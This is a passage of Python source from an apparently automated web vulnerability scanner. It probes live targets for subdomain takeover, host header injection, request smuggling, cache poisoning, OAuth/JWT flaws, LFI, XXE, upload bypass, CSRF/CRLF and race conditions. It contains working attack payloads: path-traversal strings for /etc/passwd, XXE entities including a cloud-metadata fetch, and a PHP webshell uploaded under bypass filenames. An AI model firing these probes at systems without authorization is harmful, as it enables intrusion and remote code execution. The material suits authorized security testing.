        section("[11/11] Screenshots")

        live = recon["live_urls"]
        if not live:
            log("No live URLs to screenshot", level="warn")
            return recon

        if not _cmd_exists("gowitness"):
            log("gowitness not found — skipping screenshots", level="warn")
            return recon

        live_file   = _tmp_write("", live)
        out_dir     = os.path.join(tempfile.gettempdir(), f"hunter_shots_{slug}")
        os.makedirs(out_dir, exist_ok=True)

        log(f"gowitness screenshotting {len(live)} URLs → {out_dir}", level="info")
        _run(
            f'gowitness file -f "{live_file}" --screenshot-path "{out_dir}" '
            f'--timeout 10 --threads 5 2>/dev/null',
            timeout=300,
        )

        shots = [
            os.path.join(out_dir, f)
            for f in os.listdir(out_dir)
            if f.endswith(".png")
        ] if os.path.isdir(out_dir) else []

        recon["screenshots"] = shots
        log(f"Screenshots: {len(shots)} captured → {out_dir}", level="ok")
        return recon

    # ------------------------------------------------------------------ #
    #  Step 12 — Subdomain Takeover                                        #
    # ------------------------------------------------------------------ #

    # CNAME services whose dangling records indicate takeover potential
    _TAKEOVER_SIGS: list[tuple[str, str]] = [
        ("amazonaws.com",          "AWS S3 / CloudFront — bucket not found"),
        ("github.io",              "GitHub Pages — no site found"),
        ("herokuapp.com",          "Heroku — no app at this address"),
        ("azurewebsites.net",      "Azure Web Apps — site not found"),
        ("cloudfront.net",         "CloudFront — distribution mismatch"),
        ("fastly.net",             "Fastly CDN — service not found"),
        ("netlify.app",            "Netlify — no site configured"),
        ("netlify.com",            "Netlify — no site configured"),
        ("ghost.io",               "Ghost blogging — no subscription"),
        ("cargo.site",             "Cargo — no account found"),
        ("cargocollective.com",    "Cargo Collective — no account found"),
        ("readthedocs.io",         "ReadTheDocs — no project"),
        ("helpscoutdocs.com",      "HelpScout Docs — no site"),
        ("intercom.help",          "Intercom Help — no workspace"),
        ("zendesk.com",            "Zendesk — account not found"),
        ("desk.com",               "Desk.com — account not found"),
        ("uservoice.com",          "UserVoice — no account"),
        ("surge.sh",               "Surge.sh — project not found"),
        ("bitbucket.io",           "Bitbucket Pages — no repo"),
        ("feedburner.com",         "FeedBurner — feed not found"),
        ("pantheonsite.io",        "Pantheon — no environment"),
        ("statuspage.io",          "Statuspage — no page"),
        ("strikingly.com",         "Strikingly — no site"),
        ("tilda.ws",               "Tilda — no project"),
        ("unbouncepages.com",      "Unbounce — page not found"),
        ("webflow.io",             "Webflow — no site"),
        ("wordpress.com",          "WordPress.com — no blog"),
        ("wix.com",                "Wix — no site"),
        ("squarespace.com",        "Squarespace — no site"),
        ("shopify.com",            "Shopify — no store"),
    ]

    def _step12_takeover(self, domain: str, recon: dict) -> dict:
        section("[12/21] Subdomain Takeover Detection")
        candidates: list[dict] = []
        subs = recon.get("subdomains", [])
        if not subs:
            log("No subdomains discovered — skipping takeover check.", level="warn")
            recon["takeover_candidates"] = candidates
            return recon

        def _check_sub(sub: str) -> dict | None:
            cname_out = _run(f"dig +short CNAME {sub} 2>/dev/null", timeout=10)
            if not cname_out.strip():
                return None
            cname = cname_out.strip().lower().rstrip(".")
            for sig, note in self._TAKEOVER_SIGS:
                if sig in cname:
                    resp = _http_get(f"https://{sub}", timeout=8)
                    body = resp.text.lower() if resp else ""
                    indicators = [
                        "no such bucket", "nosuchbucket", "there is no app",
                        "no such site", "doesn't exist", "project not found",
                        "github.io page", "is not yet available", "error 404",
                        "herokudns", "no such account", "not a valid site",
                    ]
                    if any(ind in body for ind in indicators):
                        return {
                            "subdomain": sub,
                            "cname":     cname,
                            "service":   note,
                            "severity":  "HIGH",
                        }
                    return {
                        "subdomain": sub,
                        "cname":     cname,
                        "service":   f"{note} (unconfirmed — check manually)",
                        "severity":  "MEDIUM",
                    }
            return None

        with ThreadPoolExecutor(max_workers=20) as ex:
            futs = {ex.submit(_check_sub, s): s for s in subs}
            for fut in as_completed(futs):
                try:
                    r = fut.result()
                    if r:
                        candidates.append(r)
                        log(f"Takeover candidate: {r['subdomain']} → {r['cname']}", level="ok")
                except Exception:
                    pass

        log(f"Takeover check: {len(candidates)} candidate(s).", level="ok")
        recon["takeover_candidates"] = candidates
        return recon

    # ------------------------------------------------------------------ #
    #  Step 13 — Host Header Injection                                     #
    # ------------------------------------------------------------------ #

    def _step13_host_header(self, recon: dict) -> dict:
        section("[13/21] Host Header Injection")
        issues: list[dict] = []
        canary = "evil-hunter-host.com"

        for url in recon.get("live_urls", [])[:15]:
            # Test Host header reflection / SSRF trigger
            for header_combo in [
                {"Host": canary},
                {"Host": canary, "X-Forwarded-Host": canary},
                {"X-Host": canary},
                {"X-Forwarded-Server": canary},
                {"X-Original-URL": f"http://{canary}/"},
            ]:
                try:
                    resp = requests.get(
                        url, headers=header_combo, timeout=8,
                        allow_redirects=False, verify=False,
                    )
                    body = resp.text
                    loc  = resp.headers.get("Location", "")
                    if canary in body or canary in loc:
                        issues.append({
                            "url":     url,
                            "header":  list(header_combo.keys())[0],
                            "detail":  f"Host header reflected in response body/Location",
                            "severity":"HIGH",
                        })
                        log(f"Host header injection: {url}", level="ok")
                        break
                    # Password-reset poisoning indicator
                    if resp.status_code in (200, 302) and "password" in url.lower() and canary in body:
                        issues.append({
                            "url":     url,
                            "header":  "Host",
                            "detail":  "Possible password-reset link poisoning",
                            "severity":"CRITICAL",
                        })
                except Exception:
                    pass

        log(f"Host header injection: {len(issues)} issue(s).", level="ok")
        recon["host_header_issues"] = issues
        return recon

    # ------------------------------------------------------------------ #
    #  Step 14 — HTTP Request Smuggling                                    #
    # ------------------------------------------------------------------ #

    def _step14_smuggling(self, recon: dict) -> dict:
        section("[14/21] HTTP Request Smuggling")
        findings: list[dict] = []

        for url in recon.get("live_urls", [])[:10]:
            parsed = urlparse(url)
            host   = parsed.netloc or parsed.hostname or url

            # CL.TE probe — send CL=6 but body is "0\r\n\r\nX" (TE style)
            clte_payload = (
                "POST / HTTP/1.1\r\n"
                f"Host: {host}\r\n"
                "Content-Length: 6\r\n"
                "Transfer-Encoding: chunked\r\n"
                "Connection: keep-alive\r\n\r\n"
                "0\r\n\r\nX"
            )
            # TE.CL probe — send TE:chunked but CL that reads only partial body
            tecl_payload = (
                "POST / HTTP/1.1\r\n"
                f"Host: {host}\r\n"
                "Content-Length: 4\r\n"
                "Transfer-Encoding: chunked\r\n"
                "Connection: keep-alive\r\n\r\n"
                "12\r\nGSMITH\r\n0\r\n\r\n"
            )

            for label, payload in [("CL.TE", clte_payload), ("TE.CL", tecl_payload)]:
                try:
                    import socket
                    s = socket.create_connection((host.split(":")[0], 443 if "https" in url else 80), timeout=8)
                    if "https" in url:
                        import ssl
                        ctx = ssl.create_default_context()
                        ctx.check_hostname = False
                        ctx.verify_mode = ssl.CERT_NONE
                        s = ctx.wrap_socket(s, server_hostname=host.split(":")[0])
                    s.sendall(payload.encode())
                    resp_raw = b""
                    s.settimeout(5)
                    try:
                        while True:
                            chunk = s.recv(4096)
                            if not chunk:
                                break
                            resp_raw += chunk
                    except socket.timeout:
                        pass
                    s.close()
                    resp_text = resp_raw.decode(errors="replace")
                    # Timeout or 400 from confusion indicates potential
                    if "400" in resp_text[:50] or "timeout" in resp_text.lower():
                        findings.append({
                            "url":      url,
                            "type":     label,
                            "detail":   f"{label} desync probe returned 400/timeout — likely smuggling surface",
                            "severity": "HIGH",
                        })
                        log(f"Smuggling hint [{label}]: {url}", level="ok")
                except Exception:
                    pass

        log(f"HTTP smuggling: {len(findings)} finding(s).", level="ok")
        recon["smuggling_findings"] = findings
        return recon

    # ------------------------------------------------------------------ #
    #  Step 15 — Cache Poisoning                                           #
    # ------------------------------------------------------------------ #

    def _step15_cache_poison(self, recon: dict) -> dict:
        section("[15/21] Cache Poisoning")
        issues: list[dict] = []
        canary_value = "hunter-cache-test-12345"

        unkeyed_headers = [
            "X-Forwarded-Host",
            "X-Forwarded-Scheme",
            "X-Forwarded-Proto",
            "X-Original-URL",
            "X-Rewrite-URL",
            "X-Host",
            "X-Forwarded-Port",
        ]

        for url in recon.get("live_urls", [])[:10]:
            for header in unkeyed_headers:
                try:
                    resp1 = requests.get(
                        url, headers={header: canary_value},
                        timeout=8, verify=False, allow_redirects=True,
                    )
                    if canary_value in resp1.text:
                        issues.append({
                            "url":      url,
                            "header":   header,
                            "detail":   f"Unkeyed header {header!r} reflected in response — cache poisoning risk",
                            "severity": "HIGH",
                        })
                        log(f"Cache poison candidate: {url} via {header}", level="ok")
                        break
                except Exception:
                    pass

            # Check for cache headers indicating cacheable responses
            try:
                resp = _http_get(url)
                if resp:
                    cache_ctrl = resp.headers.get("Cache-Control", "")
                    age        = resp.headers.get("Age", "")
                    x_cache    = resp.headers.get("X-Cache", "")
                    cf_cache   = resp.headers.get("CF-Cache-Status", "")
                    if ("public" in cache_ctrl or age or "hit" in x_cache.lower() or
                            "hit" in cf_cache.lower()):
                        issues.append({
                            "url":      url,
                            "header":   "Cache-Control",
                            "detail":   f"Response is cached (Cache-Control: {cache_ctrl}, Age: {age}, X-Cache: {x_cache}) — probe for unkeyed inputs",
                            "severity": "INFO",
                        })
            except Exception:
                pass

        log(f"Cache poisoning: {len(issues)} issue(s).", level="ok")
        recon["cache_poison_issues"] = issues
        return recon

    # ------------------------------------------------------------------ #
    #  Step 16 — OAuth / JWT Attacks                                       #
    # ------------------------------------------------------------------ #

    def _step16_oauth_jwt(self, recon: dict) -> dict:
        section("[16/21] OAuth / JWT Attacks")
        issues: list[dict] = []

        # Detect OAuth endpoints
        oauth_paths = [
            "/oauth/authorize", "/oauth2/authorize", "/auth/oauth",
            "/connect/authorize", "/oauth/token", "/oauth2/token",
            "/login/oauth", "/.well-known/openid-configuration",
            "/oauth2/callback", "/auth/callback",
        ]
        all_urls = recon.get("live_urls", [])
        base_url = all_urls[0].rstrip("/") if all_urls else ""

        found_oauth: list[str] = []
        for path in oauth_paths:
            resp = _http_get(f"{base_url}{path}", timeout=8)
            if resp and resp.status_code in (200, 302, 400, 401):
                found_oauth.append(f"{base_url}{path}")
                log(f"OAuth endpoint: {base_url}{path} ({resp.status_code})", level="ok")

        if found_oauth:
            # Missing state parameter
            for ep in found_oauth:
                if "authorize" in ep:
                    test_url = f"{ep}?response_type=code&client_id=test&redirect_uri=https%3A%2F%2Fevil.com"
                    resp = _http_get(test_url, timeout=8)
                    if resp and resp.status_code == 302:
                        loc = resp.headers.get("Location", "")
                        if "evil.com" in loc:
                            issues.append({
                                "url":      test_url,
                                "type":     "OAuth open redirect",
                                "detail":   f"redirect_uri not validated → {loc}",
                                "severity": "HIGH",
                            })
                    # Test state param absence
                    no_state_url = f"{ep}?response_type=code&client_id=test&redirect_uri={base_url}/callback"
                    resp2 = _http_get(no_state_url, timeout=8)
                    if resp2 and resp2.status_code not in (400, 403):
                        issues.append({
                            "url":      no_state_url,
                            "type":     "OAuth CSRF",
                            "detail":   "No state parameter required — CSRF attack possible",
                            "severity": "HIGH",
                        })

        # JWT analysis — check tokens collected in step 9
        for jwt_entry in recon.get("jwt_found", []):
            token = jwt_entry.get("token_prefix", "")
            if not token:
                continue
            # Check alg:none
            try:
                import base64 as _b64
                header_b64 = token.split(".")[0] + "=="
                header = _b64.urlsafe_b64decode(header_b64).decode(errors="replace")
                if '"alg":"none"' in header or '"alg": "none"' in header:
                    issues.append({
                        "url":      jwt_entry.get("url"),
                        "type":     "JWT alg:none",
                        "detail":   "JWT uses algorithm 'none' — signature verification disabled",
                        "severity": "CRITICAL",
                    })
                elif '"alg":"HS' in header:
                    issues.append({
                        "url":      jwt_entry.get("url"),
                        "type":     "JWT HMAC algorithm",
                        "detail":   f"JWT uses HS256/HS384/HS512 — test RS→HS confusion and weak-secret brute-force",
                        "severity": "MEDIUM",
                    })
            except Exception:
                pass

        # Look for exposed OAuth client secrets in crawled endpoints/params
        for url in recon.get("crawled_endpoints", [])[:50]:
            if "client_secret=" in url.lower():
                issues.append({
                    "url":      url,
                    "type":     "OAuth client_secret in URL",
                    "detail":   "OAuth client_secret exposed in URL — credential leak",
                    "severity": "CRITICAL",
                })

        log(f"OAuth/JWT: {len(issues)} issue(s). OAuth endpoints: {len(found_oauth)}", level="ok")
        recon["oauth_jwt_issues"] = issues
        return recon

    # ------------------------------------------------------------------ #
    #  Step 17 — LFI / Path Traversal                                      #
    # ------------------------------------------------------------------ #

    def _step17_lfi(self, recon: dict) -> dict:
        section("[17/21] LFI / Path Traversal")
        findings: list[dict] = []

        lfi_payloads = [
            "../../../etc/passwd",
            "..%2F..%2F..%2Fetc%2Fpasswd",
            "....//....//....//etc/passwd",
            "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
            "..%252f..%252f..%252fetc%252fpasswd",
            "/%5C../%5C../etc/passwd",
            "../../../../windows/win.ini",
            "/etc/passwd%00",
            "/proc/self/environ",
            "php://filter/convert.base64-encode/resource=/etc/passwd",
            "file:///etc/passwd",
        ]

        file_params = ["file", "path", "page", "include", "template", "doc", "document",
                       "folder", "root", "dir", "load", "read", "open", "view", "lang",
                       "locale", "theme", "layout", "module", "conf", "cfg"]

        all_urls = recon.get("historical_urls", []) + recon.get("crawled_endpoints", [])
        candidates = [u for u in all_urls if "?" in u][:30]

        for url in candidates:
            parsed   = urlparse(url)
            qparams  = parsed.query.split("&") if parsed.query else []
            for kv in qparams:
                if "=" not in kv:
                    continue
                key, val = kv.split("=", 1)
                if key.lower() in file_params or any(fp in key.lower() for fp in ["file", "path", "page"]):
                    for payload in lfi_payloads[:6]:
                        test_url = url.replace(f"{key}={val}", f"{key}={payload}")
                        resp = _http_get(test_url, timeout=8)
                        if resp and ("root:x:" in resp.text or "[extensions]" in resp.text or
                                     "for 16-bit app" in resp.text.lower()):
                            findings.append({
                                "url":      test_url,
                                "param":    key,
                                "payload":  payload,
                                "detail":   "LFI confirmed — /etc/passwd or win.ini content returned",
                                "severity": "CRITICAL",
                            })
                            log(f"LFI CONFIRMED: {test_url}", level="ok")
                            break
                        elif resp and resp.status_code == 200 and len(resp.text) > 100:
                            if payload.replace("/", "") in resp.text or "No such file" in resp.text:
                                findings.append({
                                    "url":      test_url,
                                    "param":    key,
                                    "payload":  payload,
                                    "detail":   "Possible LFI — path traversal reflected in response",
                                    "severity": "HIGH",
                                })

        log(f"LFI/path traversal: {len(findings)} finding(s).", level="ok")
        recon["lfi_findings"] = findings
        return recon

    # ------------------------------------------------------------------ #
    #  Step 18 — XXE Injection                                             #
    # ------------------------------------------------------------------ #

    def _step18_xxe(self, recon: dict) -> dict:
        section("[18/21] XXE Injection")
        findings: list[dict] = []

        xxe_payloads = [
            '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
            '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/hosts">]><foo>&xxe;</foo>',
            '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://169.254.169.254/latest/meta-data/">%xxe;]><foo/>',
        ]

        # Find XML-accepting endpoints
        xml_endpoints: list[str] = []
        all_urls = recon.get("crawled_endpoints", []) + recon.get("live_urls", [])
        for url in all_urls:
            if any(kw in url.lower() for kw in ["/xml", "/soap", "/upload", "/import", "/parse", "/process"]):
                xml_endpoints.append(url)
        # Also check endpoints that returned XML content type
        for url in recon.get("live_urls", [])[:15]:
            resp = _http_get(url)
            if resp and "xml" in resp.headers.get("Content-Type", "").lower():
                xml_endpoints.append(url)

        xml_endpoints = list(dict.fromkeys(xml_endpoints))[:15]

        for url in xml_endpoints:
            for payload in xxe_payloads[:2]:
                try:
                    resp = requests.post(
                        url,
                        data=payload,
                        headers={"Content-Type": "application/xml"},
                        timeout=10,
                        verify=False,
                    )
                    if "root:x:" in resp.text or "localhost" in resp.text:
                        findings.append({
                            "url":      url,
                            "detail":   "XXE confirmed — /etc/passwd or /etc/hosts returned",
                            "severity": "CRITICAL",
                        })
                        log(f"XXE CONFIRMED: {url}", level="ok")
                        break
                    elif resp.status_code in (500, 400) and "xml" in resp.text.lower():
                        findings.append({
                            "url":      url,
                            "detail":   "XML parser error — potential XXE surface (test OOB with Burp Collaborator)",
                            "severity": "MEDIUM",
                        })
                except Exception:
                    pass

        # Check for file upload endpoints that accept XML/DOCX/SVG
        for f_finding in recon.get("ffuf_findings", []):
            url = f_finding.get("url", "")
            if any(ext in url.lower() for ext in [".xml", ".svg", ".docx", ".xlsx"]):
                findings.append({
                    "url":      url,
                    "detail":   "XML/Office file upload endpoint found — test XXE via DOCX/SVG/XLSX",
                    "severity": "MEDIUM",
                })

        log(f"XXE: {len(findings)} finding(s).", level="ok")
        recon["xxe_findings"] = findings
        return recon

    # ------------------------------------------------------------------ #
    #  Step 19 — File Upload Bypass                                        #
    # ------------------------------------------------------------------ #

    def _step19_upload(self, recon: dict) -> dict:
        section("[19/21] File Upload Bypass")
        findings: list[dict] = []

        # Find upload endpoints
        upload_candidates: list[str] = []
        for url in recon.get("crawled_endpoints", []) + recon.get("ffuf_findings_urls", []):
            if any(kw in url.lower() for kw in ["upload", "import", "attach", "file", "avatar", "image", "media"]):
                upload_candidates.append(url)
        for f_finding in recon.get("ffuf_findings", []):
            url = f_finding.get("url", "")
            if any(kw in url.lower() for kw in ["upload", "import", "attach"]):
                upload_candidates.append(url)
        upload_candidates = list(dict.fromkeys(upload_candidates))[:10]

        php_shell  = b"<?php system($_GET['cmd']); ?>"
        svg_xss    = b'<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"><rect width="100" height="100"/></svg>'
        xxe_xml    = b'<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>'
        html_ssti  = b"{{7*7}}<h1>Hello</h1>"

        upload_tests = [
            ("shell.php",         "application/octet-stream",      php_shell,  "PHP webshell — RCE if executed"),
            ("shell.php.jpg",     "image/jpeg",                    php_shell,  "Double extension bypass"),
            ("shell.pHp",         "image/jpeg",                    php_shell,  "Case-variation extension bypass"),
            ("shell.php%00.jpg",  "image/jpeg",                    php_shell,  "Null-byte extension bypass"),
            ("image.svg",         "image/svg+xml",                 svg_xss,    "SVG XSS via file upload"),
            ("data.xml",          "application/xml",               xxe_xml,    "XXE via XML file upload"),
            ("template.html",     "text/html",                     html_ssti,  "SSTI via template upload"),
        ]

        if not upload_candidates:
            log("No upload endpoints found to test.", level="warn")
            # Still report that upload scanning was done
            findings.append({
                "url":      recon.get("target", ""),
                "detail":   "No upload endpoints automatically discovered — manually test any file upload features",
                "severity": "INFO",
            })
        else:
            for url in upload_candidates:
                for filename, mimetype, content, note in upload_tests:
                    try:
                        resp = requests.post(
                            url,
                            files={"file": (filename, content, mimetype)},
                            timeout=10,
                            verify=False,
                        )
                        if resp.status_code in (200, 201):
                            if "url" in resp.text.lower() or "path" in resp.text.lower() or "success" in resp.text.lower():
                                findings.append({
                                    "url":      url,
                                    "filename": filename,
                                    "detail":   f"Upload accepted: {note}",
                                    "severity": "CRITICAL" if "php" in filename.lower() else "HIGH",
                                })
                                log(f"Upload accepted [{filename}]: {url}", level="ok")
                    except Exception:
                        pass

        log(f"File upload: {len(findings)} finding(s).", level="ok")
        recon["upload_findings"] = findings
        return recon

    # ------------------------------------------------------------------ #
    #  Step 20 — CSRF / CRLF / Clickjacking                               #
    # ------------------------------------------------------------------ #

    def _step20_csrf_crlf(self, recon: dict) -> dict:
        section("[20/21] CSRF / CRLF / Clickjacking")
        findings: list[dict] = []

        for url in recon.get("live_urls", [])[:15]:
            try:
                resp = _http_get(url)
                if not resp:
                    continue

                # Clickjacking — missing X-Frame-Options / CSP frame-ancestors
                xfo = resp.headers.get("X-Frame-Options", "")
                csp = resp.headers.get("Content-Security-Policy", "")
                if not xfo and "frame-ancestors" not in csp.lower():
                    findings.append({
                        "url":      url,
                        "type":     "Clickjacking",
                        "detail":   "Missing X-Frame-Options and CSP frame-ancestors — page can be framed",
                        "severity": "MEDIUM",
                    })

                # CSRF — forms without anti-CSRF token
                forms = [f for f in recon.get("forms", []) if f.get("action") and f.get("method", "").lower() == "post"]
                for form in forms[:10]:
                    form_html = str(form)
                    has_csrf = any(kw in form_html.lower() for kw in [
                        "csrf", "token", "_token", "authenticity_token",
                        "nonce", "xsrf", "__requestverificationtoken",
                    ])
                    if not has_csrf:
                        findings.append({
                            "url":      url,
                            "type":     "CSRF",
                            "detail":   f"POST form at {form.get('action')} has no visible CSRF token",
                            "severity": "MEDIUM",
                        })

                # CRLF injection
                crlf_payloads = [
                    "%0d%0aSet-Cookie:hunter=injected",
                    "%0aSet-Cookie:hunter=injected",
                    "/%0d%0aLocation:https://evil.com",
                ]
                for payload in crlf_payloads:
                    test_url = url.rstrip("/") + payload
                    try:
                        resp2 = requests.get(test_url, allow_redirects=False, timeout=8, verify=False)
                        if "hunter=injected" in str(resp2.headers) or "evil.com" in resp2.headers.get("Location", ""):
                            findings.append({
                                "url":      test_url,
                                "type":     "CRLF Injection",
                                "detail":   "CRLF sequence reflected in response headers",
                                "severity": "HIGH",
                            })
                            log(f"CRLF injection: {test_url}", level="ok")
                            break
                    except Exception:
                        pass

                # Security headers audit
                missing = []
                for hdr in ["Strict-Transport-Security", "Content-Security-Policy",
                             "X-Content-Type-Options", "Referrer-Policy"]:
                    if hdr not in resp.headers:
                        missing.append(hdr)
                if missing:
                    findings.append({
                        "url":      url,
                        "type":     "Missing Security Headers",
                        "detail":   f"Headers absent: {', '.join(missing)}",
                        "severity": "LOW",
                    })

            except Exception:
                pass

        log(f"CSRF/CRLF/Clickjacking: {len(findings)} finding(s).", level="ok")
        recon["csrf_crlf_findings"] = findings
        return recon

    # ------------------------------------------------------------------ #
    #  Step 21 — Race Conditions + Information Disclosure                  #
    # ------------------------------------------------------------------ #

    def _step21_race_info(self, recon: dict) -> dict:
        section("[21/21] Race Conditions + Information Disclosure")
        findings: list[dict] = []

        all_urls = recon.get("live_urls", [])

        # --- Race condition probe --- send 20 concurrent identical requests
        race_endpoints = [u for u in recon.get("crawled_endpoints", []) + all_urls
                          if any(kw in u.lower() for kw in
                                 ["redeem", "coupon", "pay", "purchase", "transfer", "withdraw",
                                  "vote", "claim", "apply", "submit"])][:3]

        for url in race_endpoints:
            results: list[int] = []

            def _hit(u=url):
                r = _http_get(u, timeout=5)
                return r.status_code if r else 0

            with ThreadPoolExecutor(max_workers=20) as ex:
                futs2 = [ex.submit(_hit) for _ in range(20)]
                for fut in as_completed(futs2):
                    try:
                        results.append(fut.result())
                    except Exception:
                        pass

            success_count = results.count(200)
            if success_count > 1:
                findings.append({
                    "url":      url,
                    "type":     "Race Condition",
                    "detail":   f"{success_count}/20 concurrent requests returned 200 — potential race condition on state-changing endpoint",
                    "severity": "HIGH",
                })
                log(f"Race condition candidate: {url} ({success_count}/20 success)", level="ok")

        # --- Information disclosure ---
        for url in all_urls[:15]:
            resp = _http_get(url)
            if not resp:
                continue

            body = resp.text
            hdrs = dict(resp.headers)

            # Server / technology version exposure
            server = hdrs.get("Server", "")
            powered = hdrs.get("X-Powered-By", "")
            if re.search(r"\d+\.\d+", server):
                findings.append({
                    "url":      url,
                    "type":     "Version Disclosure",
                    "detail":   f"Server header reveals version: {server}",
                    "severity": "LOW",
                })
            if powered:
                findings.append({
                    "url":      url,
                    "type":     "Technology Disclosure",
                    "detail":   f"X-Powered-By: {powered}",
                    "severity": "INFO",
                })

            # Stack traces / debug info
            if any(kw in body for kw in ["Traceback (most recent", "Stack trace:", "at java.lang",
                                          "NullPointerException", "SQLException", "ORA-", "MySQL server version",
                                          "Warning: mysql_", "System.NullReference"]):
                findings.append({
                    "url":      url,
                    "type":     "Debug / Stack Trace Exposure",
                    "detail":   "Application error / stack trace visible in response — information disclosure",
                    "severity": "HIGH",
                })

            # Internal IP disclosure
            internal_ips = re.findall(
                r"\b(?:10\.\d{1,3}\.\d{1,3}\.\d{1,3}"
                r"|172\.(?:1[6-9]|2\d|3[01])\.\d{1,3}\.\d{1,3}"
                r"|192\.168\.\d{1,3}\.\d{1,3})\b",
                body,
            )
            if internal_ips:
                findings.append({
                    "url":      url,
                    "type":     "Internal IP Disclosure",
                    "detail":   f"Internal IPs in response: {', '.join(set(internal_ips[:5]))}",
                    "severity": "LOW",
                })

            # AWS metadata / credentials
            if "aws_access_key_id" in body.lower() or "AKIA" in body:
                findings.append({
                    "url":      url,
                    "type":     "AWS Credential Disclosure",
                    "detail":   "AWS access key pattern found in response",
                    "severity": "CRITICAL",
                })

        log(f"Race conditions + info disclosure: {len(findings)} finding(s).", level="ok")
        recon["race_info_findings"] = findings
        return recon

    # ------------------------------------------------------------------ #
    #  build_briefing                                                      #
    # ------------------------------------------------------------------ #

    def build_briefing(self, recon: dict) -> str:
        """Format full recon into a dense Claude briefing string."""
        lines: list[str] = []

        def _h(title: str):
            lines.append(f"\n{'='*60}")
            lines.append(f"  {title}")
            lines.append("=" * 60)

        def _s(title: str):
            lines.append(f"\n--- {title} ---")

        lines.append("# HUNTER WEB RECON BRIEFING")
        lines.append(f"Target  : {recon.get('target', 'N/A')}")
        lines.append(f"Domain  : {recon.get('domain', 'N/A')}")
        lines.append(f"Valid   : {recon.get('valid', False)}")

        _h("LIVE ATTACK SURFACE")
        live = recon.get("live_urls", [])
        lines.append(f"Live URLs ({len(live)}):")
        for u in live:
            lines.append(f"  {u}")

        _h("SUBDOMAINS")
        subs = recon.get("subdomains", [])
        lines.append(f"Total: {len(subs)}")
        for s in subs[:50]:
            lines.append(f"  {s}")
        if len(subs) > 50:
            lines.append(f"  ... and {len(subs) - 50} more")

        _h("TECHNOLOGY STACK")
        for url, techs in recon.get("tech", {}).items():
            lines.append(f"  {url}: {', '.join(str(t) for t in techs)}")

        _s("WAF")
        for url, waf in recon.get("waf", {}).items():
            lines.append(f"  {url}: {waf}")

        _h("NUCLEI FINDINGS")
        nuclei = recon.get("nuclei_findings", [])
        if nuclei:
            for f in nuclei:
                lines.append(
                    f"  [{f.get('severity', '?').upper()}] {f.get('name', '')} "
                    f"@ {f.get('url', '')} — {f.get('description', '')}"
                )
        else:
            lines.append("  No nuclei findings.")

        _h("DIRECTORY/FILE DISCOVERY (ffuf)")
        for f in recon.get("ffuf_findings", []):
            lines.append(f"  [{f.get('status')}] {f.get('url')} (len={f.get('length')})")

        _h("HISTORICAL URL INTEL")
        lines.append(f"  Total historical URLs : {len(recon.get('historical_urls', []))}")
        lines.append(f"  Interesting files     : {len(recon.get('interesting_files', []))}")
        lines.append(f"  Interesting paths     : {len(recon.get('interesting_paths', []))}")
        lines.append(f"  Unique parameters     : {len(recon.get('interesting_params', []))}")
        params = recon.get("interesting_params", [])[:50]
        if params:
            lines.append(f"  Params sample: {', '.join(params)}")

        _h("CRAWL RESULTS")
        lines.append(f"  Endpoints : {len(recon.get('crawled_endpoints', []))}")
        lines.append(f"  Forms     : {len(recon.get('forms', []))}")
        lines.append(f"  JS files  : {len(recon.get('js_files', []))}")
        for ep in recon.get("crawled_endpoints", [])[:30]:
            lines.append(f"  {ep}")

        _h("HIDDEN PARAMETERS (arjun)")
        for url, params in recon.get("hidden_params", {}).items():
            lines.append(f"  {url}: {', '.join(params)}")

        _h("VULNERABILITY FINDINGS")

        _s("CORS Issues")
        cors = recon.get("cors_issues", [])
        if cors:
            for issue in cors:
                lines.append(f"  {issue}")
        else:
            lines.append("  None detected.")

        _s("SSRF Candidates")
        ssrf = recon.get("ssrf_candidates", [])
        if ssrf:
            for c_ in ssrf:
                lines.append(f"  {c_.get('url')} — payload: {c_.get('payload')} (status {c_.get('status')})")
        else:
            lines.append("  None detected.")

        _s("Open Redirects")
        redir = recon.get("open_redirects", [])
        if redir:
            for r in redir:
                lines.append(f"  {r.get('url')} — param={r.get('param')} → {r.get('location')}")
        else:
            lines.append("  None detected.")

        _s("SQLi")
        sqli = recon.get("sqli_findings", [])
        if sqli:
            for f in sqli:
                lines.append(f"  {f}")
        else:
            lines.append("  None detected.")

        _s("XSS")
        xss = recon.get("xss_findings", [])
        if xss:
            for f in xss:
                lines.append(f"  {f.get('detail', f)}")
        else:
            lines.append("  None detected.")

        _s("HTTP Smuggling Hints")
        for h in recon.get("smuggling_hints", []):
            lines.append(
                f"  {h.get('url')} — TE: {h.get('Transfer-Encoding')}, CL: {h.get('Content-Length')}"
            )

        _s(".git Exposed")
        for g in recon.get("git_exposed", []):
            lines.append(f"  {g}")

        _s("JWT in Responses")
        for j in recon.get("jwt_found", []):
            lines.append(f"  {j.get('url')} — token: {j.get('token_prefix')}")

        _h("WORDPRESS")
        wp = recon.get("wordpress", {})
        if wp.get("detected"):
            lines.append(f"  Users   : {wp.get('users', [])}")
            lines.append(f"  Plugins : {wp.get('plugins', [])}")
            lines.append(f"  Themes  : {wp.get('themes', [])}")
            for v in wp.get("vulns", []):
                lines.append(f"  PLUGIN VULN: {v.get('name')} → {v.get('issues')}")
            for raw_line in wp.get("raw_findings", []):
                lines.append(f"  {raw_line}")
        else:
            lines.append("  WordPress not detected.")

        _h("SCREENSHOTS")
        shots = recon.get("screenshots", [])
        lines.append(f"  {len(shots)} screenshots captured.")
        for s in shots[:10]:
            lines.append(f"  {s}")

        _h("SUBDOMAIN TAKEOVER")
        takeovers = recon.get("takeover_candidates", [])
        if takeovers:
            for t in takeovers:
                lines.append(f"  [{t.get('severity')}] {t.get('subdomain')} → {t.get('cname')} ({t.get('service')})")
        else:
            lines.append("  No takeover candidates detected.")

        _h("HOST HEADER INJECTION")
        hhi = recon.get("host_header_issues", [])
        if hhi:
            for h in hhi:
                lines.append(f"  [{h.get('severity')}] {h.get('url')} via {h.get('header')}: {h.get('detail')}")
        else:
            lines.append("  No host header injection detected.")

        _h("HTTP REQUEST SMUGGLING")
        smuggling = recon.get("smuggling_findings", [])
        if smuggling:
            for s in smuggling:
